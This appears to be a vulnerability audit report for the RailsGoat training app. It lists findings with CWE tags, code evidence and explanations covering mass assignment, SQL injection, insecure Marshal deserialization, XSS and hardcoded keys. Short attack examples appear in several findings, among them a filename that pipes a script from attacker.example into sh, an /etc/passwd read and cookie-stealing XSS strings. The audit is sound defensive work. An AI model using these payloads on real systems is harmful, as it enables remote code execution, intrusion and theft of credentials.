
## Dockerfile

_No vulnerabilities found._

## app/controllers/admin_controller.rb

### [CRITICAL] Missing authorization check bypass via `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` before_action is only executed when `admin_param` returns true, i.e. when `params[:admin_id]` is not the string `"1"`. By adding `admin_id=1` to any admin request, an attacker makes `admin_param` return false and bypasses the admin authorization check. This allows unprivileged users to access `dashboard`, `analytics`, `get_all_users`, and to call `update_user`/`delete_user` on the admin account (e.g., changing the admin password or deleting the admin), resulting in full administrative compromise.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The update action takes the entire `params[:user]` hash and passes it directly to `User#update` after only removing blank password fields. No strong parameters or allowlist is used, so a request can include `user[admin]=true` (or any other User attribute) and the attribute will be written to the database. This is a classic mass-assignment vulnerability that lets an attacker grant themselves or any target user the admin role.

### [HIGH] SQL injection in analytics field selection
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end

@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `params[:field]` is expected to be a hash, and its keys are joined into a comma-separated string that is passed to `Analytics.hits_by_ip` as the column list. These keys are not validated or quoted, so an attacker can supply a key such as `id, (SELECT ...)` to inject arbitrary SQL into the query. Because the `admin_id=1` bypass removes the admin check, any user can exploit this to read or modify database content.

### [MEDIUM] Missing authorization on `get_user` exposes admin status
- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` before_action and does not verify that the current user owns the requested `admin_id`. Any authenticated user can call `/admin/get_user?admin_id=<target>` and learn whether the target user has the admin flag. This is an IDOR/broken access control issue that leaks sensitive role information.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Broken Access Control: Unauthenticated Arbitrary Model Data Exposure via User-Controlled Constantize
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-284
- **Evidence**:
```ruby
skip_before_action :authenticated
before_action :mobile_request?
...
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.find(params[:id]).to_json
...
  model = params[:class].classify.constantize
  respond_with model.all.to_json
```
- **Explanation**: The controller disables authentication and the only gate is `mobile_request?`, which trusts the client-controlled `User-Agent` header. An attacker can spoof `User-Agent: Android` and request `GET /api/v1/mobile/show?class=User&id=1` to read any record, or `GET /api/v1/mobile/index?class=User` to dump every record of any ActiveRecord model. Because `params[:class]` is passed directly to `classify.constantize`, the attacker controls which class is queried, exposing all application data (users, tokens, PII, etc.) without authentication. The endpoint must require authentication and whitelist allowed classes/resources instead of resolving arbitrary constants from user input.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
    #protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, so Rails will not verify the CSRF authenticity token on state-changing requests. If the application relies on cookie/session authentication, an attacker can forge cross-site POST/PUT/DELETE requests while the victim is authenticated, leading to unauthorized actions such as changing settings, deleting records, or performing admin operations.

### [HIGH] Host header injection in mailer URL options
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-644
- **Evidence**:
```
ActionMailer::Base.default_url_options[:protocol] = request.protocol
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The mailer’s default URL host and protocol are taken directly from the current HTTP request’s `Host` header. An attacker can send a request with `Host: attacker.com` (for example, to a password-reset or other email-generating endpoint), causing generated emails to contain links pointing to `attacker.com`. This enables password-reset poisoning and phishing, and can lead to account takeover. Because `ActionMailer::Base.default_url_options` is global state, a single malicious request can also poison URLs for other users’ emails.

## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary File Read via Unsafe Reflection and Unvalidated Path
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: An attacker controls both `params[:type]` and `params[:name]`. By requesting an endpoint such as `/benefit_forms/download?type=String&name=/etc/passwd`, `String.new(path)` returns the attacker-supplied path and `send_file` streams that file to the client. This allows any authenticated (or unauthenticated, depending on the global auth setup) user to download arbitrary files readable by the Rails process, including source code, database credentials, and secret keys. The use of `constantize` on user input is also unsafe reflection and may allow instantiation of arbitrary application classes. The fix is to whitelist allowed file types and confine `name` to a basename inside `Rails.root/public/data`, never passing user input directly to `constantize` or `send_file`.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization of User-Supplied Marshal Data (RCE)
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is Base64-decoded and passed directly to `Marshal.load`. An attacker can submit a malicious serialized Ruby object (e.g., a gadget chain) to achieve arbitrary code execution on the server. Because `skip_before_action :authenticated` is set, this is remotely exploitable without authentication and results in full server compromise and account takeover.

### [MEDIUM] Reflected XSS via `html_safe` Flash Message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `email` parameter is interpolated into a string marked as `html_safe` and stored in the flash. An attacker can craft a URL such as `/password_resets/send_forgot_password?email=<script>alert(document.cookie)</script>` for an unknown email. The controller stores this as a flash error and redirects to login; when the login page renders the flash, the script executes because the string is marked safe and is not escaped. This allows session hijacking or other client-side attacks.

### [HIGH] Weak Password Reset Token
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The password reset token is generated from the user's ID and an MD5 hash of the user's email. Both values are not secret: user IDs are often sequential/enumerable and email addresses are frequently known. The token contains no random component and does not expire. An attacker who knows a victim's ID and email can compute a valid token and pass `confirm_token`, defeating the password reset protection and enabling account takeover.

## app/controllers/pay_controller.rb



## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect in login flow
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` after a successful login. An attacker can craft a login link such as `/sessions/new?url=https://evil.com` and, after the victim authenticates, the victim is redirected to an external attacker-controlled site. This enables phishing and can be used to steal credentials or trick users into visiting malicious pages. The redirect target should be validated to allow only relative paths or an allowlisted internal URL.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS in email validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The regex contains nested quantifiers (`([a-zA-Z0-9\-]+\.)+`) and is anchored with `^...$`, allowing catastrophic backtracking on long non-matching input. An unauthenticated attacker can send many requests with a crafted `email` parameter such as `a` repeated thousands of times followed by `!` to consume CPU and tie up Rails workers. Rails 8’s `Regexp.timeout` limits each match to about 1 second, but the endpoint is still exploitable for resource-exhaustion denial of service.

### [HIGH] ReDoS in username validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: This is the canonical nested-quantifier ReDoS pattern. Inputs like `"a" * N + "!"` cause exponential backtracking. Because the action is unauthenticated, any remote attacker can repeatedly call `?username=aaaa...!` to force expensive regex evaluation until `Regexp.timeout` fires, enabling denial of service against the Rails application.

### [HIGH] Missing authentication on TutorialsController actions
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: The controller disables the application-wide `authenticated` before-action for all actions. Unless these endpoints are explicitly intended to be public, this is an authentication bypass. In particular, the ReDoS endpoints `redos_email` and `redos_username` become remotely exploitable without credentials, allowing unauthenticated attackers to launch denial-of-service attacks.

## app/controllers/users_controller.rb

### [CRITICAL] Mass assignment in user signup (`permit!` allows privilege escalation)
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` marks every client-supplied parameter as allowed. The `create` action is public (`skip_before_action :authenticated, only: [:new, :create]`), so an attacker can register with `user[admin]=1` (or another privileged attribute). Since `User` has an `admin` attribute (explicitly permitted in `user_params_without_password`), this lets an unauthenticated attacker create an administrator account.

### [HIGH] SQL injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `params[:user][:id]` value is interpolated directly into a SQL string. An authenticated user can send a crafted `user[id]` value such as `' OR '1'='1' --` to change the query logic. Combined with the subsequent `user.update(user_params_without_password)`, this can be used to modify arbitrary user records, including setting `admin=true`.

### [HIGH] Missing authorization check in `update` (IDOR)
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the loaded user belongs to `current_user`. Any authenticated user can change `params[:user][:id]` to another user's ID and update that user's email, name, or `admin` flag. This is a broken access control vulnerability leading to account takeover and privilege escalation.

### [HIGH] Mass assignment of `admin` in `update`
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The permitted parameters explicitly include `:admin`. Because the `update` action does not restrict the target user to the current user, an attacker can update any user (including themselves) and set `admin=true`. Even if the IDOR were fixed, this would still allow any logged-in user to grant themselves administrator privileges.

## app/controllers/work_info_controller.rb

### [HIGH] Missing authorization check (IDOR) on work info lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The `index` action looks up a user solely from the `user_id` parameter and renders the work info view for any non-admin user without verifying that the currently authenticated user is authorized to access that user’s work information. An attacker can simply change `user_id` in the request to view another user’s work details. The check only blocks admin targets, so all regular users’ work info is exposed. This is a horizontal privilege escalation / broken access control vulnerability. The differing response also leaks whether a target user exists and whether they are an admin.

## app/models/benefits.rb

### [CRITICAL] OS command injection via unsanitized filename in shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}")
```
- **Explanation**: `file.original_filename` is user-controlled and is interpolated directly into a shell command executed by `system`. An attacker can upload a file whose name contains shell metacharacters, e.g. `foo; curl attacker.example/shell.sh | sh;`, and when `backup == "true"` the command is executed with the privileges of the Rails application. This results in remote code execution.

### [HIGH] Path traversal / arbitrary file write via unsanitized filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is used directly to build the destination path without calling `File.basename` or otherwise validating the filename. An attacker can supply a name such as `../../../config/application.rb` and overwrite arbitrary files writable by the Rails process. Because the file content is also attacker-controlled, this can lead to overwriting application code, configuration, or other sensitive files, potentially resulting in code execution or denial of service.

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-916
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)   # line 45
...
self.password = Digest::MD5.hexdigest(self.password)  # line 55
```
- **Explanation**: Passwords are stored and verified using unsalted MD5, a fast, non-password-suitable digest. An attacker who obtains the database dump can crack passwords offline at high speed or use rainbow tables. Use a dedicated slow, salted password hash such as bcrypt or Argon2.

### [MEDIUM] Password validation can be bypassed, allowing passwordless or weak accounts
- **File**: `app/models/user.rb:5`
- **CWE**: CWE-287
- **Evidence**:
```
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
                     on: :create,
                     if: :password
```
- **Explanation**: The `if: :password` guard skips the entire validation block when `password` is `nil`, so the `presence: true` requirement is not enforced. Additionally, `on: :create` disables these checks during updates. Any code path relying on this validation can create users without a password or update a password to a blank/weak value, weakening authentication.

### [LOW] User enumeration through distinct authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: The authentication method returns different errors for an unknown email and an incorrect password. An attacker can enumerate registered email addresses by observing the error message. Return a generic authentication failure for both cases.

## app/models/work_info.rb

### [HIGH] Sensitive SSN data may be stored in plaintext because encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save` hook that would automatically encrypt the SSN before persistence is commented out. Unless every code path that creates or updates a `WorkInfo` manually calls `encrypt_ssn`, the `SSN` attribute is written to the database in plaintext. An attacker who obtains database access, a backup, or logs can read full Social Security numbers.

### [MEDIUM] Unauthenticated AES-CBC encryption for sensitive SSN data
- **File**: `app/models/work_info.rb:39`
- **CWE**: CWE-353
- **Evidence**:
```
def cipher_type
  "aes-256-cbc"
end
```
- **Explanation**: AES-CBC provides confidentiality but no integrity or authentication. An attacker with write access to the database can tamper with `encrypted_ssn`; when the record is later decrypted, the resulting plaintext can be altered without detection, or padding-oracle behavior may be exposed. For sensitive values such as SSNs, an authenticated encryption mode such as AES-GCM (or adding a separate HMAC) should be used.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via html_safe on user-controlled first_name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-controlled data (e.g., from signup/profile update). Calling `html_safe` bypasses Rails' automatic output escaping, so any HTML or JavaScript stored in the field is rendered verbatim. Because the header is rendered on every authenticated page, a stored payload in `first_name` executes in the browser of the affected user. An attacker who can set this value (directly, or indirectly via CSRF/admin edit) can run arbitrary JavaScript in the victim's session, potentially leading to session hijacking, account takeover, or data theft. The developer comment explicitly marks this as a vulnerability.

### [LOW] Cross-Site Request Forgery on logout (GET-based logout)
- **File**: `app/views/layouts/shared/_header.html.erb:57`
- **CWE**: CWE-352
- **Evidence**:
```
<%= link_to logout_path, class: "dropdown-item text-danger" do %>
```
- **Explanation**: The logout action is rendered as a plain GET link. If the logout route is GET (as implied by the working `link_to`), an attacker can force a logged-in user to log out by embedding a resource such as `<img src="https://target/logout">` in a page. The browser will send the GET request with the user's session cookie, terminating the session. This is a CSRF weakness with low impact (forced logout). The logout should be performed via a CSRF-protected POST/DELETE form, e.g., `button_to` with `method: :delete`.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via unsafe `document.write` of URL hash parameter
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: An attacker can craft a URL such as `https://victim/login#x=<img src=x onerror=alert(document.cookie)>` or `#x=<svg onload=alert(1)>`. The value after `=` is decoded and written directly into the DOM via `document.write`, causing arbitrary HTML/JavaScript execution in the victim's browser. Because the payload is in the URL fragment, it is never sent to the server, bypassing server-side filters and WAFs. This can be used to hijack authenticated sessions, perform actions on behalf of the victim, or inject phishing content.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt and IV in source code
- **File**: `config/initializers/constants.rb:2-3`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The application initializes cryptographic material (a token salt and an initialization vector) with static, publicly known values committed to source code. An attacker who obtains the source code (or who knows these common constants) can reuse the salt/IV to forge access tokens, predict derived secrets, or break confidentiality/integrity of any encryption using these values. If the IV is reused across encryptions, it can also enable known-plaintext attacks and ciphertext manipulation. These values must be moved to a secure secret manager and generated randomly per deployment/operation.

## config/initializers/key.rb

### [HIGH] Hardcoded cryptographic key in initializer
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```ruby
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The application defines a hardcoded cryptographic key in source code. Anyone with access to the repository can extract this key. If `KEY` is used as `secret_key_base`, an encryption key, or a signing secret, an attacker can forge signed cookies, tamper with session data, decrypt protected data, or forge authentication tokens. The comment confirms this is intentionally insecure, but in a real application this is a critical secret-management flaw and the key must be loaded from a secure external source such as an environment variable or secrets manager.

## config/initializers/session_store.rb

### [MEDIUM] Sensitive Cookie Without 'HttpOnly' Flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which makes it accessible to JavaScript via `document.cookie`. If an attacker can execute any script in the application (e.g., through a stored or reflected XSS vulnerability), they can steal the session cookie and impersonate the victim. The HttpOnly flag should be enabled to prevent client-side script access to session cookies.

## openshift-configs/Dockerfile

### [HIGH] Use of outdated Ruby base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is end-of-life and no longer receives security patches. It contains multiple publicly known vulnerabilities in the interpreter and bundled libraries (e.g., REXML denial-of-service, unsafe JSON object creation, and other issues). If the application processes untrusted input using these components, an attacker can cause denial of service or potentially achieve remote code execution inside the container. Use a currently supported and patched Ruby base image, and rebuild the image regularly.
